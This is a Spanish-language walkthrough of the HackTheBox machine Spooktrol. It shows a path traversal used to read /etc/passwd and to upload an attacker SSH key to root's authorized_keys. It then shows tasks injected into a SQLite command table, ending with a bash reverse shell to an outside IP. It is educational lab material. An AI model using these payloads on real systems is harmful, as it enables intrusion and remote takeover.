---
title: Spooktrol
platform: HackTheBox
difficulty: Hard
os: Linux
releaseDate: 2021-10-26
date: 2026-12-07
publishedAt: 2026-12-07
tags: [api, python, sql, sqlite, burpsuite, Linux, Hard, HTB]
image: ./thumb.png
imageShape: round
userRank: 252 
rating: 5.0
---

---

# Descripcion

Spooktrol es una máquina de dificultad dificil de Hack The Box que pone a prueba nuestros conocimientos de enumeración web, explotación de vulnerabilidades y movimiento lateral. Durante su resolución, tendremos que identificar una vulnerabilidad de Path Traversal que permite leer y escribir archivos arbitrarios, aprovechándola para obtener acceso inicial como `root` dentro de un contenedor Docker. Posteriormente, mediante el análisis de una base de datos SQLite y el funcionamiento de un sistema de tareas, conseguiremos ejecutar comandos y obtener acceso como `root` en la máquina host.

---

# Enumeración

## Nmap

Comenzamos realizando un escaneo completo de puertos para identificar los servicios expuestos en la máquina.

```bash
$ nmap -p- --open --min-rate 5000 -Pn -n -sS -v 10.129.96.46

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-06 01:09 +0100
Initiating SYN Stealth Scan at 01:09
Scanning 10.129.96.46 [65535 ports]
Discovered open port 80/tcp on 10.129.96.46
Discovered open port 22/tcp on 10.129.96.46
Discovered open port 2222/tcp on 10.129.96.46
Completed SYN Stealth Scan at 01:09, 12.52s elapsed (65535 total ports)
Nmap scan report for 10.129.96.46
Host is up (0.046s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
2222/tcp open  EtherNetIP-1

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 12.60 seconds
           Raw packets sent: 66074 (2.907MB) | Rcvd: 65535 (2.621MB)
```


Una vez identificados los puertos abiertos, realizamos un segundo escaneo utilizando scripts de reconocimiento y detección de versiones para obtener más información sobre los servicios.

```bash
$ nmap -p22,80,2222 -sC -sV 10.129.96.46

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-06 01:11 +0100
Nmap scan report for 10.129.96.46
Host is up (0.12s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 ea:84:21:a3:22:4a:7d:f9:b5:25:51:79:83:a4:f5:f2 (RSA)
|   256 b8:39:9e:f4:88:be:aa:01:73:2d:10:fb:44:7f:84:61 (ECDSA)
|_  256 22:21:e9:f4:85:90:87:45:16:1f:73:36:41:ee:3b:32 (ED25519)
80/tcp   open  http    Uvicorn
|_http-title: Site doesn't have a title (application/json).
| http-robots.txt: 1 disallowed entry
|_/file_management/?file=implant
|_http-server-header: uvicorn
2222/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 16:77:76:8a:65:a3:db:23:11:21:66:6e:e4:c3:f2:32 (RSA)
|   256 61:92:eb:7a:a9:14:d7:60:51:00:0c:44:21:a2:61:08 (ECDSA)
|_  256 75:c1:96:9c:69:aa:c8:74:ef:4f:72:bd:62:53:e9:4c (ED25519)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 9.55 seconds
```

Nmap nos indica que el servidor web utiliza **Uvicorn** y, además, encuentra un archivo `robots.txt` que contiene una ruta interesante: `/file_management/?file=implant`. Este endpoint recibe un parámetro llamado `file`, por lo que vamos a investigarlo.

## Web

Utilizamos WhatWeb para identificar las tecnologías empleadas por el servidor web.

```bash
$ whatweb http://10.129.96.46

whatweb http://10.129.96.46
http://10.129.96.46 [200 OK] Country[RESERVED][ZZ], HTTPServer[uvicorn], IP[10.129.96.46]
```

- Web

![Pasted-image-20261206011440.png](./Images/Pasted-image-20261206011440.png)

Si accedemos a la página principal, recibimos una respuesta en formato `JSON` que contiene un campo llamado `auth`. Parece que la aplicación nos está proporcionando una cookie de autenticación.

Vamos a probar el endpoint que hemos encontrado anteriormente en el archivo `robots.txt`.

```bash
$ curl 'http://10.129.96.46/file_management/?file=implant'

Warning: Binary output can mess up your terminal. Use "--output -" to tell
curl to output it to your terminal anyway, or
Warning: consider "--output <FILE>" to save it to a file.
```

La respuesta de `curl` indica que el servidor está intentando devolver un archivo binario. Vamos a descargarlo utilizando el parámetro `-o`.

```bash
$ curl 'http://10.129.96.46/file_management/?file=implant' -o implant
```

Ahora vamos a comprobar si podemos utilizar el parámetro `file` para acceder a otros archivos del sistema.

```bash
$ curl 'http://10.129.96.46/file_management/?file=../../../../../../etc/passwd'

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:101:101:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
systemd-network:x:102:103:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:103:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:104:105::/nonexistent:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
```

Perfecto, hemos conseguido leer `/etc/passwd` utilizando una vulnerabilidad de **Path Traversal**. Esto nos permite acceder a archivos fuera del directorio previsto por la aplicación.

Antes de continuar, vamos a enumerar los directorios y archivos disponibles en el servidor web utilizando Gobuster.

```bash
$ gobuster dir -u http://10.129.112.55 -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt -t 100 -x txt,bak
```

![Pasted-image-20261206014238.png](./Images/Pasted-image-20261206014238.png)

Entre los resultados encontramos también un endpoint llamado `file_upload`. Vamos a comprobar si podemos subir archivos utilizando Burp Suite.

# Shell como root en contenedor

## Subida de archivos
![Pasted-image-20261207015256.png](./Images/Pasted-image-20261207015256.png)

Al intentar subir un archivo, el servidor nos devuelve un error `500`. Vamos a probar a incluir la cookie `auth` que hemos obtenido anteriormente en la página principal.

![Pasted-image-20261207015402.png](./Images/Pasted-image-20261207015402.png)

Esta vez recibimos un mensaje indicando que el archivo se ha subido correctamente. Vamos a comprobar si podemos acceder a él mediante el endpoint de gestión de archivos.

```bash
$ curl 'http://10.129.112.55/file_management/?file=test.txt'

TEST%
```

Como podemos observar, el servidor nos devuelve el contenido del archivo que acabamos de subir.

Ahora vamos a comprobar si podemos aprovechar el **Path Traversal** también durante la subida de archivos, intentando escribir fuera del directorio destinado a almacenar las subidas.

![Pasted-image-20261207015628.png](./Images/Pasted-image-20261207015628.png)

```bash
$ curl 'http://10.129.112.55/file_management/?file=../../../../../../test.txt'

TEST%
```

## Subiendo clave publica

Perfecto, podemos escribir archivos en el directorio raíz de la máquina. Esto nos permite plantear la posibilidad de que la aplicación esté ejecutándose con privilegios de `root`.

Si esto es así, podríamos escribir nuestra clave pública en el archivo `authorized_keys` del usuario root y conseguir acceso mediante SSH.

Vamos a probar a escribir un archivo en `/root/.ssh/authorized_keys`.

![Pasted-image-20261207015856.png](./Images/Pasted-image-20261207015856.png)

```bash
$ curl 'http://10.129.112.55/file_management/?file=../../../../../../root/.ssh/authorized_keys'

TEST%
```

Hemos comprobado que podemos escribir en la ruta indicada. Por tanto, vamos a repetir el procedimiento, esta vez subiendo nuestra clave pública para poder autenticarnos mediante SSH.

![Pasted-image-20261207020224.png](./Images/Pasted-image-20261207020224.png)


Una vez subida nuestra clave pública, vamos a intentar conectarnos mediante SSH. El puerto 22 no nos permite acceder, así que probaremos con el puerto 2222, que también tiene el servicio SSH expuesto.

```bash
$ ssh -p 2222 root@10.129.112.55 -i id_rsa
```

![Pasted-image-20261207020335.png](./Images/Pasted-image-20261207020335.png)

# Shell como root

## Enumeracion

¡Perfecto! Hemos conseguido acceso como `root`. Sin embargo, antes de continuar, vamos a comprobar si nos encontramos en el sistema principal o dentro de un contenedor.

```bash
$ cat /proc/1/cgroup

12:hugetlb:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
11:freezer:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
10:memory:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
9:pids:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
8:perf_event:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
7:rdma:/
6:blkio:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
5:net_cls,net_prio:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
4:cpuset:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
3:devices:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
2:cpu,cpuacct:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
1:name=systemd:/docker/3297a731661da8b211f253f61dffb5bb9c5c1526d1f4034721a1fc0490a4f438
0::/system.slice/containerd.service
```

Efectivamente, estamos dentro de un contenedor Docker. Por tanto, todavía necesitamos encontrar una forma de acceder al sistema principal.


Navegando por el sistema encontramos los archivos de la aplicación web. Vamos a inspeccionar su directorio para ver qué información podemos obtener.

```bash
$ ls -la /opt/spook2

total 44
drwxr-xr-x 1 root root    94 Dec  7 01:38 .
drwxr-xr-x 1 root root    12 Oct 21  2021 ..
-rw-r--r-- 1 root root   371 Oct 21  2021 Dockerfile
drwxr-xr-x 1 root root    90 Oct 21  2021 app
drwxr-xr-x 1 root root    30 Dec  7 00:46 files
-rw-r--r-- 1 root root   115 Oct 20  2021 server.py
-rw-r--r-- 1 root root 36864 Dec  7 01:38 sql_app.db
```

## RCE

Entre los archivos encontramos una base de datos SQLite llamada `sql_app.db`. Vamos a examinarla para comprobar si contiene información interesante.

Primero, listamos las tablas disponibles:

```sql
sqlite> .tables

checkins  sessions  tasks
```

Encontramos tres tablas: `checkins`, `sessions` y `tasks`. Vamos a revisar su contenido.

### Checkins

![Pasted-image-20261207024101.png](./Images/Pasted-image-20261207024101.png)

Esta tabla parece almacenar los registros de comprobación (*check-ins*) que permiten verificar que una sesión continúa activa.

### Sessions

![Pasted-image-20261207024147.png](./Images/Pasted-image-20261207024147.png)

En esta tabla encontramos el registro de las sesiones existentes. En nuestro caso, aparece la sesión correspondiente a `spooktrol`.

### Tasks

![Pasted-image-20261207024219.png](./Images/Pasted-image-20261207024219.png)

Esta tabla contiene las tareas que deben ejecutarse en una sesión determinada. Vamos a consultar su estructura y los registros almacenados mediante `.dump`.

```bash
$ .dump tasks

PRAGMA foreign_keys=OFF;
BEGIN TRANSACTION;
CREATE TABLE tasks (
    id INTEGER NOT NULL,
    target VARCHAR,
    status INTEGER,
    task INTEGER,
    arg1 VARCHAR,
    arg2 VARCHAR,
    result VARCHAR,
    PRIMARY KEY (id)
);
INSERT INTO tasks VALUES(1,'10a6dd5dde6094059db4d23d7710ae12',1,1,'whoami','',X'726f6f740a');
CREATE INDEX ix_tasks_id ON tasks (id);
COMMIT;
```

Observando el registro existente, podemos hacernos una idea de cómo funciona el sistema de tareas. El campo `target` identifica la sesión a la que va dirigida la tarea, mientras que `arg1` contiene el comando que se debe ejecutar.

También podemos observar que el campo `status` tiene el valor `1` en la tarea ya ejecutada. Por tanto, vamos a probar a insertar una nueva tarea con `status` establecido en `0`, para comprobar si el sistema la recoge y ejecuta durante el siguiente check-in.

En este caso, vamos a ejecutar el comando `id`.

```sql
INSERT INTO tasks VALUES(2,'10a6dd5dde6094059db4d23d7710ae12',0,1,'id','','');
```

![Pasted-image-20261207025359.png](./Images/Pasted-image-20261207025359.png)

Como podemos observar, el comando `id` se ha ejecutado correctamente y el resultado aparece almacenado en la base de datos.

Esto significa que podemos utilizar el mecanismo de tareas para ejecutar comandos en el entorno donde se encuentra el agente. Vamos a aprovecharlo para obtener una reverse shell.

## Reverse Shell

Primero, ponemos nuestra máquina a la escucha en el puerto `7777` utilizando Netcat.

```bash
$ nc -nvlp 7777
```

A continuación, insertamos una nueva tarea en la base de datos con el comando necesario para establecer la conexión inversa hacia nuestra máquina.

```sql
INSERT INTO tasks VALUES(3,'10a6dd5dde6094059db4d23d7710ae12',0,1,'bash -c "bash -i >& /dev/tcp/10.10.15.170/7777 0>&1"','','');
```

![Pasted-image-20261207025648.png](./Images/Pasted-image-20261207025648.png)

¡Perfecto! Recibimos la conexión inversa y conseguimos acceso como `root` a la máquina principal `spooktrol`.